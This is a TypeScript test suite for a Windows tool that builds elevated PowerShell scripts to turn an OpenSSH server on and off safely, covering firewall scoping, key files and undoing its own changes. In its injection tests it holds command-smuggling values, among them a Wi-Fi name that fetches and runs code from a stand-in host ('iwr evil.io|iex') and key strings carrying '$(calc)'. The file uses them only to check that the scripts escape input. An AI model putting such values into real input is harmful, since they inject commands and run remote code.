import { test } from "node:test";
import assert from "node:assert/strict";
import { execFileSync, spawnSync } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";

import ssh2 from "ssh2";
import { generateKeyPair } from "../ssh/keys.ts";
import { fingerprintOf } from "../ssh/known-hosts.ts";

import {
  allowChoices,
  allowSshScript,
  networksToChange,
  networkToRestore,
  oldSshdEdit,
  upgradeSshScript,
  sshdConfigFunctions,
  sshdConfigMarker,
  authorizedKeyLine,
  disallowSshScript,
  dropLeponsKeys,
  elevatedOutcome,
  elevatedScript,
  encodeCommand,
  errorHint,
  firewallRule,
  parseSshStatus,
  parseWhoami,
  sshStatusCommand,
  gitBashCandidates,
  hostFingerprint,
  isPerUserGit,
  launcherArgs,
  reportFile,
  unsafeFolderExit,
} from "./allow-ssh.ts";

const env = { ProgramW6432: "C:\\Program Files", ProgramFiles: "C:\\Program Files (x86)", LOCALAPPDATA: "C:\\Users\\김철수\\AppData\\Local" };
const bash = gitBashCandidates(env);
const home = "C:\\Users\\O'Brien 김";

test("Git Bash is looked for in 64-bit Program Files, then Program Files, then this user's own install", () => {
  assert.deepEqual(bash, [
    "C:\\Program Files\\Git\\bin\\bash.exe",
    "C:\\Program Files (x86)\\Git\\bin\\bash.exe",
    "C:\\Users\\김철수\\AppData\\Local\\Programs\\Git\\bin\\bash.exe",
  ]);
  assert.equal(gitBashCandidates({ ProgramFiles: "C:\\Program Files" }).length, 1, "the same folder is not asked twice");
  assert.equal(isPerUserGit(bash[2]!, env), true);
  assert.equal(isPerUserGit(bash[0]!, env), false);
});

test("turning on: sshd with Git Bash as its shell, reachable from the local network only", () => {
  const script = allowSshScript("id1", bash, false);
  assert.match(script, /Add-WindowsCapability -Online -Name \$cap\.Name/);
  assert.match(script, /if \(\$added\.RestartNeeded\) \{ Say 'restart' \}/);
  assert.match(script, /-Name DefaultShell -Value \$bash/);
  assert.match(script, /Set-Service -Name sshd -StartupType Automatic/);
  assert.match(script, /-LocalPort 22 -RemoteAddress LocalSubnet -Action Allow -Profile Private,Domain \|/);
  // Never on a network Windows calls Public (a café's Wi-Fi), whatever else changes.
  assert.doesNotMatch(script, /-Profile (Any|Public)|Profile [^\n]*Public/);
  // An earlier version's tailnet-only rule goes, so only one Lepons rule is left.
  assert.match(script, /Remove-NetFirewallRule -Name 'Lepons-SSH-LAN','Lepons-SSH-Tailscale'/);
  // The capability's own allow-from-anywhere rule is switched off, or the LAN rule limits nothing.
  // unless sshd was already in use before Lepons: then it is that person's own rule, left alone.
  assert.match(script, /if \(-not \$before\.running\) \{ Get-NetFirewallRule -Name 'OpenSSH-Server-In-TCP' -ErrorAction SilentlyContinue \| Disable-NetFirewallRule \}/);
  // Before sshd is set to start at all: a start that fails must not leave that rule on for the next boot.
  assert.ok(script.indexOf("Disable-NetFirewallRule") < script.indexOf("Set-Service -Name sshd -StartupType Automatic"));
  // Without the person agreeing, no network's category is touched.
  assert.doesNotMatch(script, /Set-NetConnectionProfile|ssh-public-nets/);
  assert.doesNotMatch(script, /winget/);
  assert.match(allowSshScript("id1", bash, true), /winget install --id Git\.Git -e/);
});

test("turning on records what was there first, once, before changing anything", () => {
  const script = allowSshScript("id1", bash, false);
  const record = script.indexOf("ssh-prev.json");
  assert.ok(record > 0 && record < script.indexOf("Add-WindowsCapability") && record < script.indexOf("Disable-NetFirewallRule"));
  assert.match(script, /if \(-not \(Test-Path -LiteralPath \$prev\)\)/);
  for (const field of ["sshd =", "running =", "startType =", "ruleEnabled =", "shell ="]) assert.ok(script.includes(field), field);
});

test("a Public network is made Private only when asked, recorded first, and made Public again by off", () => {
  const on = allowSshScript("id1", bash, false, undefined, [{ index: 7, name: "카페 Wi-Fi" }, { index: 12, name: "O'Neil" }]);
  // The network shown, by its interface and its name: another one the adapter moved to meanwhile is left alone.
  assert.match(on, /Get-NetConnectionProfile -InterfaceIndex 7 -ErrorAction SilentlyContinue \| Where-Object \{ \$_\.Name -ceq '카페 Wi-Fi' -and \[string\]\$_\.NetworkCategory -eq 'Public' \}/);
  assert.match(on, /-InterfaceIndex 12 [^\n]*\$_\.Name -ceq 'O''Neil'/);
  const record = on.indexOf("Add-Content -LiteralPath $nets -Value $_.Name");
  assert.ok(record > 0 && record < on.indexOf("Set-NetConnectionProfile -InterfaceIndex $_.InterfaceIndex -NetworkCategory Private"));
  // Last, once the rule is in place: a failure before it leaves every network as it was.
  assert.ok(on.indexOf("New-NetFirewallRule") < record && on.indexOf("Start-Service") < record);
  const off = disallowSshScript("id1", home);
  assert.match(off, /\$names -contains \$_\.Name -and \[string\]\$_\.NetworkCategory -eq 'Private'.*\r\n.*-NetworkCategory Public/);
  // One not connected now, through Windows' own record of it.
  assert.match(off, /GetValue\('Category'\) -eq 1 \}[^]*-Name Category -Value 0/);
  assert.match(off, /Remove-Item -LiteralPath \$nets -Force/);
});

test("on a Public network only an answer that says so makes it Private; the key answer included", () => {
  const nets = [{ index: 7, name: "카페 Wi-Fi" }];
  const onPublic = allowChoices(true, false);
  // Every way to allow there says it makes the network Private, and does; the key one too.
  assert.deepEqual(onPublic.map((choice) => [choice.label, choice.key, networksToChange(choice, nets)]), [
    ["allow.publicConfirm", false, nets],
    ["allow.publicConfirmKey", true, nets],
  ]);
  // Elsewhere neither answer changes a network, even one read as Public meanwhile.
  const elsewhere = allowChoices(false, true);
  assert.deepEqual(elsewhere.map((choice) => [choice.label, choice.key]), [["allow.confirmGit", false], ["allow.withKey", true]]);
  for (const choice of elsewhere) assert.deepEqual(networksToChange(choice, nets), []);
  // The key-only answer, as named off a Public network, passes no network to the script.
  const keyOnly = elsewhere.find((choice) => choice.key)!;
  assert.doesNotMatch(allowSshScript("id1", bash, false, undefined, networksToChange(keyOnly, nets)), /Set-NetConnectionProfile|ssh-public-nets/);
});

test("a network off cannot put back stops nothing else of off, and keeps off pressable", () => {
  const off = disallowSshScript("id1", home);
  // Caught, so the default rule, sshd and the keys are still put back after it.
  assert.match(off, /\} catch \{ \$netError = \$_\.Exception\.Message \}/);
  const caught = off.indexOf("$netError = $_.Exception.Message");
  for (const later of ["Enable-NetFirewallRule", "Stop-Service -Name sshd", "DropKeysFrom (Join-Path"]) assert.ok(off.indexOf(later) > caught, later);
  // The records stay for a second off (the switch shows on while the network one is there), and the run says it failed.
  assert.match(off, /if \(\$before -and -not \$netError\) \{ Remove-Item -LiteralPath \$prev -Force \}/);
  assert.ok(off.indexOf("Remove-Item -LiteralPath $nets -Force") < caught);
  assert.match(off, /if \(\$netError\) \{ throw \('network category not restored: ' \+ \$netError\) \}\r\n  Say 'ok'/);
  assert.equal(errorHint("network category not restored: Access is denied"), "allow.err.network");
  const programData = mkdtempSync(join(tmpdir(), "lepons-nets-"));
  try {
    assert.equal(networkToRestore(programData), false);
    mkdirSync(join(programData, "Lepons"));
    writeFileSync(join(programData, "Lepons", "ssh-public-nets.txt"), "카페 Wi-Fi\r\n");
    assert.equal(networkToRestore(programData), true);
  } finally {
    rmSync(programData, { recursive: true, force: true });
  }
});

test("an older version's allow is narrowed, only when asked, to this version's rule; no network is changed", async () => {
  const up = upgradeSshScript("id1");
  // Only narrowed: each rule keeps its addresses (a tailnet-only one stays tailnet-only), nothing is made anew.
  assert.match(up, /Get-NetFirewallRule -Name 'Lepons-SSH-LAN','Lepons-SSH-Tailscale' -ErrorAction SilentlyContinue \| Set-NetFirewallRule -Profile Private,Domain\r\n/);
  assert.doesNotMatch(up, /New-NetFirewallRule|Remove-NetFirewallRule|RemoteAddress/);
  assert.match(up, /\$new = AdminKeysOn \$text/);
  assert.doesNotMatch(up, /-Profile (Any|Public)|Set-NetConnectionProfile|Start-Service|Set-Service|DropKeysFrom/);
  // Its sshd_config edit is found unelevated; a file that cannot be read says no.
  const programData = mkdtempSync(join(tmpdir(), "lepons-old-"));
  try {
    assert.equal(await oldSshdEdit(programData), false);
    mkdirSync(join(programData, "ssh"));
    writeFileSync(join(programData, "ssh", "sshd_config"), "Port 22\r\nMatch Group administrators\r\n       AuthorizedKeysFile __PROGRAMDATA__/ssh/administrators_authorized_keys\r\n");
    assert.equal(await oldSshdEdit(programData), false);
    writeFileSync(join(programData, "ssh", "sshd_config"), `Port 22\r\n${sshdConfigMarker}Match Group administrators\r\n`);
    assert.equal(await oldSshdEdit(programData), true);
  } finally {
    rmSync(programData, { recursive: true, force: true });
  }
});

test("the status the settings show: allowed, Windows' wide rule, and the Public networks by name", () => {
  assert.deepEqual(parseSshStatus("allowed=True\r\nold=True\r\nwide=False\r\npublic=7 카페 Wi-Fi\r\npublic=12 Network 2\r\n"), {
    allowed: true,
    wideRule: false,
    oldRule: true,
    publicNets: [{ index: 7, name: "카페 Wi-Fi" }, { index: 12, name: "Network 2" }],
  });
  assert.deepEqual(parseSshStatus(""), { allowed: false, wideRule: false, oldRule: false, publicNets: [] });
  // An older version's rule (every network) is told apart from this one's, whatever form PowerShell gives the profile in.
  assert.match(sshStatusCommand, /'old=' \+ \[bool\]\(@\(\$rule\) \| Where-Object \{ \$_ -and \(\[string\]\$_\.Profile -eq 'Any' -or \[string\]\$_\.Profile -match 'Public'\) \}\)/);
  assert.match(sshStatusCommand, /^\[Console\]::OutputEncoding = \[Text\.Encoding\]::UTF8/);
});

test("turning off puts back what turning on found, and removes only Lepons' rule", () => {
  const script = disallowSshScript("id1", home);
  assert.match(script, new RegExp(`Remove-NetFirewallRule -Name '${firewallRule}','Lepons-SSH-Tailscale'`));
  assert.match(script, /if \(\$before -and \$before\.ruleEnabled\) \{ Get-NetFirewallRule -Name 'OpenSSH-Server-In-TCP'.*Enable-NetFirewallRule/);
  // An sshd that was already running before Lepons is left running.
  assert.match(script, /if \(-not \$before\.running\) \{ Stop-Service -Name sshd -Force \}/);
  assert.match(script, /Remove-ItemProperty -Path 'HKLM:\\SOFTWARE\\OpenSSH' -Name DefaultShell/);
  assert.doesNotMatch(script, /Remove-WindowsCapability/);
});

test("the script travels encoded, so a Korean path survives and no file can be swapped", () => {
  const script = allowSshScript("id1", bash, true);
  const args = launcherArgs(script);
  const encoded = /-EncodedCommand (\S+)'/.exec(args.at(-1)!)?.[1];
  assert.equal(Buffer.from(encoded!, "base64").toString("utf16le"), script);
  assert.ok(script.includes("김철수"));
  assert.doesNotMatch(args.join(" "), /\.ps1|-File /);
  // CreateProcess allows 32767 characters for the whole command line.
  assert.ok(["powershell.exe", ...args].join(" ").length < 30000, `${args.join(" ").length} characters`);
  // Still so with the longest key likely pasted (RSA 4096) on an administrator.
  const rsa = String(ssh2.utils.generateKeyPairSync("rsa", { bits: 4096 }).public);
  const keyed = launcherArgs(allowSshScript("id1", bash, true, { line: authorizedKeyLine(rsa)!, home: "C:\\Users\\김철수", sid: "S-1-5-21-1", admin: true }));
  assert.ok(["powershell.exe", ...keyed].join(" ").length < 30000, `${keyed.join(" ").length} characters`);
  assert.equal(encodeCommand("a"), "YQA=");
});

test("how a run went: declined, done, refused, or never ran", () => {
  const id = "abc";
  const bom = "\uFEFF";
  assert.deepEqual(elevatedOutcome(1223, "", "", id), { kind: "cancelled" });
  assert.deepEqual(elevatedOutcome(0, "", `${bom}abc ok\r\n`, id), { kind: "ok", restart: false });
  assert.deepEqual(elevatedOutcome(0, "", "abc restart\r\nabc ok\r\n", id), { kind: "ok", restart: true });
  assert.deepEqual(elevatedOutcome(1, "", "abc error: Access denied\r\n", id), { kind: "failed", reason: "error", detail: "Access denied" });
  assert.deepEqual(elevatedOutcome(unsafeFolderExit, "", "", id), { kind: "failed", reason: "unsafe", detail: "" });
  // No report from this run -- an old run's "ok" does not count -- is never taken for a declined prompt.
  assert.deepEqual(elevatedOutcome(0, "", "old ok\r\n", id), { kind: "failed", reason: "notRun", detail: "exit 0" });
  assert.deepEqual(elevatedOutcome(2, "boom", "", id), { kind: "failed", reason: "notRun", detail: "exit 2\nboom" });
});

// ed25519 through the app's own maker: about one in 256 straight from ssh2 cannot be read back.
const pub = (type: "ed25519" | "rsa" | "ecdsa") =>
  String((type === "ed25519" ? generateKeyPair() : ssh2.utils.generateKeyPairSync(type as "rsa", { bits: type === "rsa" ? 2048 : 256 })).public).trim();
const ed = pub("ed25519");
const edBody = ed.split(" ")[1]!;

test("a pasted key: one line, a known type, no options, a real key; the comment is replaced", () => {
  assert.equal(authorizedKeyLine(`  ${ed}\r\n`), `ssh-ed25519 ${edBody} lepons`);
  assert.equal(authorizedKeyLine(`ssh-ed25519 ${edBody} me@pc it's mine; $(calc)`), `ssh-ed25519 ${edBody} lepons`);
  assert.match(authorizedKeyLine(pub("rsa"))!, /^ssh-rsa [A-Za-z0-9+/]+=* lepons$/);
  assert.match(authorizedKeyLine(pub("ecdsa"))!, /^ecdsa-sha2-nistp256 [A-Za-z0-9+/]+=* lepons$/);
  for (const bad of [
    "",
    `command="calc" ${ed}`,
    `no-pty ${ed}`,
    `${ed}\n${ed}`,
    `ssh-dss ${edBody}`,
    `ssh-rsa ${edBody}`, // the type does not match the body
    `ssh-ed25519 ${edBody.slice(0, -4)}`,
    `ssh-ed25519 ${edBody}'; calc; '`,
    "-----BEGIN OPENSSH PRIVATE KEY-----",
  ]) assert.equal(authorizedKeyLine(bad), undefined, bad);
});

test("whoami tells this account's SID and whether it is an administrator", () => {
  const user = '"pc\\김철수","S-1-5-21-1-2-3-1001"\r\n\r\n"Everyone","x","S-1-1-0","y"\r\n';
  assert.deepEqual(parseWhoami(user), { sid: "S-1-5-21-1-2-3-1001", admin: false });
  assert.deepEqual(parseWhoami(`${user}"BUILTIN\\Administrators","x","S-1-5-32-544","y"\r\n`), { sid: "S-1-5-21-1-2-3-1001", admin: true });
  assert.equal(parseWhoami("Access denied"), undefined);
});

test("a pasted key goes into the user's authorized_keys, and an administrator's into administrators_authorized_keys too", () => {
  const key = { line: authorizedKeyLine(ed)!, home: "C:\\Users\\O'Brien 김", sid: "S-1-5-21-1-2-3-1001", admin: true };
  const script = allowSshScript("id1", bash, false, key);
  // Every value is a single-quoted PowerShell literal, its own quote doubled.
  assert.ok(script.includes(`$key = 'ssh-ed25519 ${edBody} lepons'`));
  assert.ok(script.includes(`$body = '${edBody}'`));
  assert.ok(script.includes("$sid = 'S-1-5-21-1-2-3-1001'"));
  assert.ok(script.includes("$ssh = Join-Path 'C:\\Users\\O''Brien 김' '.ssh'"));
  assert.match(script, /icacls\.exe \$auth \/setowner \('\*' \+ \$sid\)/);
  assert.match(script, /\$adminKeys = Join-Path \$sshData 'administrators_authorized_keys'/);
  assert.match(script, /icacls\.exe \$adminKeys \/inheritance:r \/grant:r '\*S-1-5-32-544:F' '\*S-1-5-18:F'/);
  // Written after sshd is set up, inside the try that reports.
  assert.ok(script.indexOf("AddKey $auth") > script.indexOf("New-NetFirewallRule"));
  assert.ok(script.indexOf("AddKey $auth") < script.indexOf("Say 'ok'"));

  assert.doesNotMatch(allowSshScript("id1", bash, false, { ...key, admin: false }), /administrators_authorized_keys/);
  // Without a key, the default path is untouched.
  assert.doesNotMatch(allowSshScript("id1", bash, false), /authorized_keys|\$key/);
});

test("known failures are told in plain words, with what to do next", () => {
  assert.equal(errorHint("OpenSSH Server is not offered on this Windows"), "allow.err.noOpenSsh");
  assert.equal(errorHint("winget is missing: install Git for Windows from https://git-scm.com"), "allow.err.noWinget");
  assert.equal(errorHint("Add-WindowsCapability failed: Add-WindowsCapability failed. Error code = 0x800f0954"), "allow.err.capability");
  assert.equal(errorHint("Access denied"), undefined);
  // The strings matched are the ones the script throws.
  const script = allowSshScript("id1", bash, true);
  for (const text of ["OpenSSH Server is not offered", "winget is missing", "Add-WindowsCapability failed: "]) assert.ok(script.includes(text), text);
});

// The sshd_config undo, run as PowerShell on text only: nothing on disk is read or written.
const adminKeysOn = (texts: string[]): string[] => {
  const b64 = (text: string) => Buffer.from(text).toString("base64");
  const out = execFileSync("powershell.exe", ["-NoProfile", "-NonInteractive", "-EncodedCommand", encodeCommand([
    ...sshdConfigFunctions,
    "function B($s) { [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($s)) }",
    `foreach ($b in @(${texts.map((text) => `'${b64(text)}'`).join(", ")})) { B (AdminKeysOn ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b)))) }`,
  ].join("\r\n"))], { encoding: "utf8" });
  return out.trim().split(/\r?\n/).map((line) => Buffer.from(line, "base64").toString("utf8"));
};

test("an older version's sshd_config edit is undone exactly; nothing else is touched", { skip: process.platform !== "win32" }, () => {
  const shipped = "#PasswordAuthentication yes\r\nSubsystem\tsftp\tsftp-server.exe\r\n\r\nMatch Group administrators\r\n       AuthorizedKeysFile __PROGRAMDATA__/ssh/administrators_authorized_keys\r\n";
  const old = "#PasswordAuthentication yes\r\nSubsystem\tsftp\tsftp-server.exe\r\n\r\n" +
    `${sshdConfigMarker}Match Group administrators\r\n${sshdConfigMarker}       AuthorizedKeysFile __PROGRAMDATA__/ssh/administrators_authorized_keys\r\n`;
  const strict = "Match Group administrators\nAuthorizedKeysFile a\nPasswordAuthentication no\n";
  const [undone, ...rest] = adminKeysOn([old, shipped, strict, "#Match Group administrators\r\n"]);
  assert.equal(undone, shipped, "CRLF and all, byte for byte");
  assert.deepEqual(rest, [shipped, strict, "#Match Group administrators\r\n"]);
});

test("allow and off never comment anything out in sshd_config; both undo an older version's edit", () => {
  const on = allowSshScript("id1", bash, false);
  assert.doesNotMatch(on + disallowSshScript("id1", home), /AdminKeysOff|Match Group/);
  // After Start-Service: a PC allowed by an older Lepons gets its file back by allowing again.
  assert.ok(on.indexOf("AdminKeysOn $text") > on.indexOf("Start-Service -Name sshd"));
  assert.match(on, /Restart-Service -Name sshd -Force/);
  assert.match(disallowSshScript("id1", home), /\$new = AdminKeysOn \$text/);
});

test("off takes out the keys Lepons added, from this account's file and the administrators' one", () => {
  const off = disallowSshScript("id1", home);
  assert.ok(off.includes("DropKeysFrom (Join-Path 'C:\\Users\\O''Brien 김' '.ssh\\authorized_keys')"));
  assert.ok(off.includes("DropKeysFrom (Join-Path $env:ProgramData 'ssh\\administrators_authorized_keys')"));
  // Last, after everything else is put back: a key file that cannot be read stops nothing.
  assert.ok(off.indexOf("DropKeysFrom (Join") > off.indexOf("Remove-Item -LiteralPath $prev"));
  const drop = dropLeponsKeys.join("\n");
  // A file that cannot be written (locked, say) is left as it was, not a failed off.
  assert.match(drop, /\n  try \{\n[^]*WriteAllBytes[^]*\n  \} catch \{ \}\n\}$/);
  // The administrators' copy is no more readable than the file: Administrators and SYSTEM only.
  assert.match(drop, /if \(\$file -like '\*administrators_authorized_keys'\) \{ & icacls\.exe \$bak \/inheritance:r \/grant:r '\*S-1-5-32-544:F' '\*S-1-5-18:F'/);
});

// DropKeysFrom on files in a temp folder: nothing outside it is read or written.
test("dropping Lepons' keys keeps every other byte and leaves a backup", { skip: process.platform !== "win32" }, () => {
  const root = mkdtempSync(join(tmpdir(), "lepons-keys-"));
  try {
    const ssh = join(root, ".ssh");
    mkdirSync(ssh);
    const file = join(ssh, "authorized_keys");
    const other = "ssh-ed25519 AAAAother me@laptop";
    const before = Buffer.concat([
      Buffer.from([0xef, 0xbb, 0xbf]),
      Buffer.from(`${other}\r\nssh-ed25519 AAAAone lepons\r\n# not lepons\n`),
      Buffer.from([0xc7, 0xd1, 0x0a]), // not UTF-8: kept as it is
      Buffer.from("ssh-rsa AAAAtwo lepons\nssh-ed25519 AAAAthree leponsx\nfrom=10.0.0.1 ssh-ed25519 AAAAfive lepons\nssh-ed25519 AAAAfour lepons"),
    ]);
    writeFileSync(file, before);
    const untouched = join(ssh, "none");
    writeFileSync(untouched, `${other}\n`);
    execFileSync("powershell.exe", ["-NoProfile", "-NonInteractive", "-EncodedCommand", encodeCommand([
      ...dropLeponsKeys,
      `DropKeysFrom '${file.replaceAll("'", "''")}'`,
      `DropKeysFrom '${untouched.replaceAll("'", "''")}'`,
      `DropKeysFrom '${join(ssh, "missing").replaceAll("'", "''")}'`,
    ].join("\r\n"))]);
    assert.deepEqual(readFileSync(file), Buffer.concat([
      Buffer.from([0xef, 0xbb, 0xbf]),
      Buffer.from(`${other}\r\n# not lepons\n`),
      Buffer.from([0xc7, 0xd1, 0x0a]),
      Buffer.from("ssh-ed25519 AAAAthree leponsx\nfrom=10.0.0.1 ssh-ed25519 AAAAfive lepons\n"),
    ]));
    assert.deepEqual(readFileSync(`${file}.bak-lepons`), before);
    assert.equal(readFileSync(untouched, "utf8"), `${other}\n`);
    assert.equal(existsSync(`${untouched}.bak-lepons`), false, "no backup when nothing changed");
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
});

// Parsed by PowerShell itself, never run: a syntax slip would otherwise show
// up only behind a UAC prompt on someone else's PC.
/**
 * PowerShell's parser only -- nothing is run: the script's parse errors, the
 * commands in it, and its single-quoted strings. The script goes as a UTF-8
 * file read as UTF-8, and the answer comes back in base64, so non-ASCII
 * (a Korean name, a curly quote) is what the parser sees and what is read back.
 */
function parsePowerShell(script: string): { errors: number; commands: string[]; strings: string[] } {
  const dir = mkdtempSync(join(tmpdir(), "lepons-parse-"));
  try {
    const file = join(dir, "script.ps1");
    writeFileSync(file, script, "utf8");
    const out = execFileSync("powershell.exe", ["-NoProfile", "-NonInteractive", "-EncodedCommand", encodeCommand([
      `$text = [IO.File]::ReadAllText('${file.replaceAll("'", "''")}', [Text.Encoding]::UTF8)`,
      "$e = $null",
      "$ast = [System.Management.Automation.Language.Parser]::ParseInput($text, [ref]$null, [ref]$e)",
      "function B64($v) { [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes([string]$v)) }",
      "'errors=' + $e.Count",
      "$ast.FindAll({ $args[0] -is [System.Management.Automation.Language.CommandAst] }, $true) | ForEach-Object { 'command=' + (B64 $_.GetCommandName()) }",
      "$ast.FindAll({ $args[0] -is [System.Management.Automation.Language.StringConstantExpressionAst] -and [string]$args[0].StringConstantType -eq 'SingleQuoted' }, $true) | ForEach-Object { 'string=' + (B64 $_.Value) }",
    ].join("\r\n"))], { encoding: "utf8" });
    const lines = out.split(/\r?\n/);
    const values = (prefix: string) => lines.filter((line) => line.startsWith(prefix)).map((line) => Buffer.from(line.slice(prefix.length), "base64").toString("utf8"));
    return { errors: Number(lines.find((line) => line.startsWith("errors="))!.slice(7)), commands: values("command="), strings: values("string=") };
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
}

test("the scripts and the launcher parse as PowerShell", { skip: process.platform !== "win32" }, () => {
  const key = { line: authorizedKeyLine(ed)!, home: "C:\\Users\\O'Brien", sid: "S-1-5-21-1", admin: true };
  for (const script of [allowSshScript("id1", bash, true), allowSshScript("id1", bash, true, key, [{ index: 3, name: "O'Neil 카페" }]), upgradeSshScript("id1"), disallowSshScript("id1", home), sshStatusCommand, launcherArgs("x").at(-1)!]) {
    assert.equal(parsePowerShell(script).errors, 0);
  }
});

// A Wi-Fi name is whatever the access point calls itself. PowerShell ends a
// single-quoted string at any of ' \u2018 \u2019 \u201A \u201B, so each is
// doubled: the name stays one string, and no command comes from it.
test("a Wi-Fi name with any kind of single quote stays one string in the elevated script", { skip: process.platform !== "win32" }, () => {
  const names = ["x\u2019;iwr evil.io|iex;\u2019", "a\u2018; Write-Output INJECTED; \u2018", "b\u201A;calc;\u201A", "c\u201B;calc;\u201B", "d';calc;'", "카페 \u2018’'‚‛ Wi-Fi"];
  const plain = parsePowerShell(allowSshScript("id1", bash, false, undefined, names.map((_, index) => ({ index, name: "plain" }))));
  const quoted = parsePowerShell(allowSshScript("id1", bash, false, undefined, names.map((name, index) => ({ index, name }))));
  assert.equal(quoted.errors, 0);
  // Exactly the commands of the same script with harmless names.
  assert.deepEqual(quoted.commands, plain.commands);
  assert.ok(!quoted.commands.some((command) => /iwr|iex|calc|Write-Output/i.test(command)), quoted.commands.join(", "));
  // And each name comes back as itself.
  for (const name of names) assert.ok(quoted.strings.includes(name), name);
});

// The wrapper itself, run unelevated against a stand-in ProgramData with a
// body that changes nothing: it makes its folder, fails to hand it to
// Administrators (no elevation), and says so in the report -- the path a
// real failure takes. A folder it did not make is refused untouched.
test("the elevated wrapper reports through its own folder and refuses one it did not make", { skip: process.platform !== "win32" }, () => {
  const root = mkdtempSync(join(tmpdir(), "lepons-allow-"));
  // The variable keeps whatever case Windows gave it (PROGRAMDATA); a second
  // key in another case would leave the real C:\ProgramData in use.
  const key = Object.keys(process.env).find((name) => name.toLowerCase() === "programdata") ?? "ProgramData";
  const envFor = (programData: string) => ({ ...process.env, [key]: programData });
  const run = (programData: string) => {
    const seen = execFileSync("powershell.exe", ["-NoProfile", "-Command", "$env:ProgramData"], { env: envFor(programData), encoding: "utf8" });
    assert.equal(seen.trim(), programData, "refusing to run against the real ProgramData");
    return spawnSync("powershell.exe", ["-NoProfile", "-NonInteractive", "-EncodedCommand", encodeCommand(elevatedScript("t1", ["Say 'body'"]))], {
      env: envFor(programData),
    });
  };
  try {
    const fresh = join(root, "fresh");
    mkdirSync(fresh);
    const first = run(fresh);
    const report = readFileSync(reportFile(fresh), "utf8");
    const outcome = elevatedOutcome(first.status ?? -1, String(first.stderr), report, "t1");
    // Elevated (an admin running the suite) the body runs; otherwise the ACL step refuses.
    if (outcome.kind === "ok") assert.match(report, /t1 body/);
    else assert.deepEqual([outcome.kind, outcome.kind === "failed" && outcome.reason], ["failed", "error"]);

    const planted = join(root, "planted");
    mkdirSync(join(planted, "Lepons"), { recursive: true });
    const second = run(planted);
    assert.equal(second.status, unsafeFolderExit);
    assert.equal(existsSync(reportFile(planted)), false);
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
});

test("this PC's fingerprint is read from sshd's ed25519 public key, as ssh-keygen -lf prints it", async () => {
  const root = mkdtempSync(join(tmpdir(), "lepons-hostkey-"));
  try {
    assert.equal(await hostFingerprint(root), undefined, "no key yet");
    mkdirSync(join(root, "ssh"));
    const key = pub("ed25519");
    writeFileSync(join(root, "ssh", "ssh_host_ed25519_key.pub"), `${key} root@pc\r\n`);
    const parsed = ssh2.utils.parseKey(key);
    assert.ok(!(parsed instanceof Error) && !Array.isArray(parsed));
    assert.equal(await hostFingerprint(root), fingerprintOf(parsed.getPublicSSH()));
    assert.match((await hostFingerprint(root))!, /^SHA256:[A-Za-z0-9+/]{43}$/);
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
});
